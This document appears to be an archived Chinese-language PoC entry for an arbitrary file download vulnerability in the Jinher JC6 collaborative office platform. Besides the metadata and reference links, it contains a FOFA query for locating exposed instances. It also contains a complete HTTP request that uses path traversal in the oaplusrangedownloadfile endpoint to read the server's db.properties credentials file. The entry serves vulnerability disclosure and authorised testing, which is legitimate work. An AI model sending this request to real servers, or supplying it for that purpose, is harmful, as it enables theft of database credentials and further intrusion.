---
title: 金和JC6协同管理平台oaplusrangedownloadfile存在文件下载漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: 金和
product: 金和JC6协同管理平台
published: '2024-12-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8595.html
biupoc_url: https://poc.biu.life/ti/aNe5SrpMNx8o5kgUr8FeDu5Pz28XPU6GXdgIzZe_UqV3EejWvgqPPVG3S-JELJvWfn0rIiywtBw1fwzCxZg_p9YQRmV4mvnQYiFhyriJGX1v8CvZQPTyzzETqkiIWJ_HoU4pDng
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8CJC6%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0oaplusrangedownloadfile%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8595.html
- https://cn-sec.com/archives/4035761.html
- https://cn-sec.com/archives/3522178.html
- https://blog.csdn.net/fushuang333/article/details/135659309
- https://gitea.com/Run0nceEx/POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 金和JC6协同管理平台oaplusrangedownloadfile存在文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aNe5SrpMNx8o5kgUr8FeDu5Pz28XPU6GXdgIzZe_UqV3EejWvgqPPVG3S-JELJvWfn0rIiywtBw1fwzCxZg_p9YQRmV4mvnQYiFhyriJGX1v8CvZQPTyzzETqkiIWJ_HoU4pDng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：金和JC6协同管理平台
- **收录日期**：2024-12-15
- **PoC 状态**：Public

## 描述

金和数字化智能办公平台（简称JC6）是一款结合了人工智能技术的数字化办公平台，为企业带来了智能化的办公体验和全面的数字化转型支持。金和JC6协同管理平台oaplusrangedownloadfile存在文件下载漏洞，攻击者可利用该漏洞获取服务器敏感信息。

## PoC

```http
# 金和JC6协同管理平台oaplusrangedownloadfile存在文件下载漏洞



金和数字化智能办公平台（简称JC6）是一款结合了人工智能技术的数字化办公平台，为企业带来了智能化的办公体验和全面的数字化转型支持。金和JC6协同管理平台oaplusrangedownloadfile 存在文件下载漏洞，攻击者可利用该漏洞获取服务器敏感信息。



## fofa



```javascript

app="Jinher-OA"

```



## poc



```javascript

GET /jc6/JHSoft.WCF/login/oaplusrangedownloadfile?filename=../WEB-INF/classes/db.properties HTTP/1.1

Host: 

accept: */*

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36

Accept-Encoding: gzip, deflate, br

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```



![图片](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202412132156695.webp)







## 漏洞来源



- https://mp.weixin.qq.com/s/TjNcd628M9COW2H9nTMPKQ
```

独立文件：[`pocs/2024/2024_金和jc6协同管理平台oaplusrangedownloadfile存在文件下载漏洞.http`](../../pocs/2024/2024_金和jc6协同管理平台oaplusrangedownloadfile存在文件下载漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8595.html
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8CJC6%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0oaplusrangedownloadfile%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8595.html
- https://cn-sec.com/archives/4035761.html
- https://cn-sec.com/archives/3522178.html
- https://blog.csdn.net/fushuang333/article/details/135659309
- https://gitea.com/Run0nceEx/POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
